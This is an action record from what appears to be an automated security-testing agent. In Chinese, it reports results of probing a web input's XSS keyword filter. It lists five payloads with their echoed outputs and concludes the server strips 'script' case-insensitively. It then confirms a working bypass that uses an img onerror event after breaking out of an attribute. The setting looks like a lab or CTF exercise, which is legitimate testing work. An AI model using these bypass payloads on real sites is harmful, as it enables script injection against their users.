# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 大写XSS关键字过滤检测结论\n\n5个探针全部发送完毕，结果如下：\n\n| # | 探针输入 | 回显结果 | XSS保留 | 过滤行为 |\n|---|----------|----------|---------|----------|\n| 1 | `alert('XSS')` | `alert('XSS')` | ✅ 完整保留 | 无过滤 |\n| 2 | `\u003cscript\u003ealert(\"XSS\")\u003c/script\u003e` | `\u003c\u003ealert(\"XSS\")\u003c/\u003e` | ✅ 完整保留 | 仅移除script关键字 |\n| 3 | `\u003cimg src=x onerror=\"alert(String.fromCharCode(88,83,83))\"\u003e` | 完整回显 | N/A(未用字面XSS) | 无过滤 |\n| 4 | `\u003ca href=\"javascript:alert('XSS')\"\u003eclick\u003c/a\u003e` | `\u003ca href=\"java:alert('XSS')\"\u003eclick\u003c/a\u003e` | ✅ 完整保留 | javascript→java(script被移除) |\n| 5 | `\u003c/div\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e\u003cdiv\u003e` | `\u003c/div\u003e\u003c\u003ealert('XSS')\u003c/\u003e\u003cdiv\u003e` | ✅ 完整保留 | 仅移除script关键字 |\n\n### 过滤策略最终确认\n- **过滤规则**：服务端对所有输入执行 `re.sub(r'script', '', input, flags=re.IGNORECASE)` 式的字符串移除，不区分上下文（标签内、属性值中、协议名中均被移除）。\n- **大写XSS字符串**：完全不受过滤，在所有5个探针响应中均原样保留。\n- **额外发现**：`javascript:` 协议会被过滤为 `java:`（因包含script子串），因此基于javascript:伪协议的payload不可用；但事件属性(onerror/onload/onfocus等)不含script关键字，完全不受影响。\n\n### 绕过方案确认\n有效payload格式：`\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e`\n- `\"` 跳出value属性\n- `\u003e` 关闭input标签\n- `\u003cimg src=x onerror=...\u003e` 不含script关键字，不被过滤\n- `alert('XSS')` 中XSS大写完整保留","identifier":"xss_keyword_filter_result","next_movements":[{"id":"test_capital_xss_filter","op":"done"}]}
```

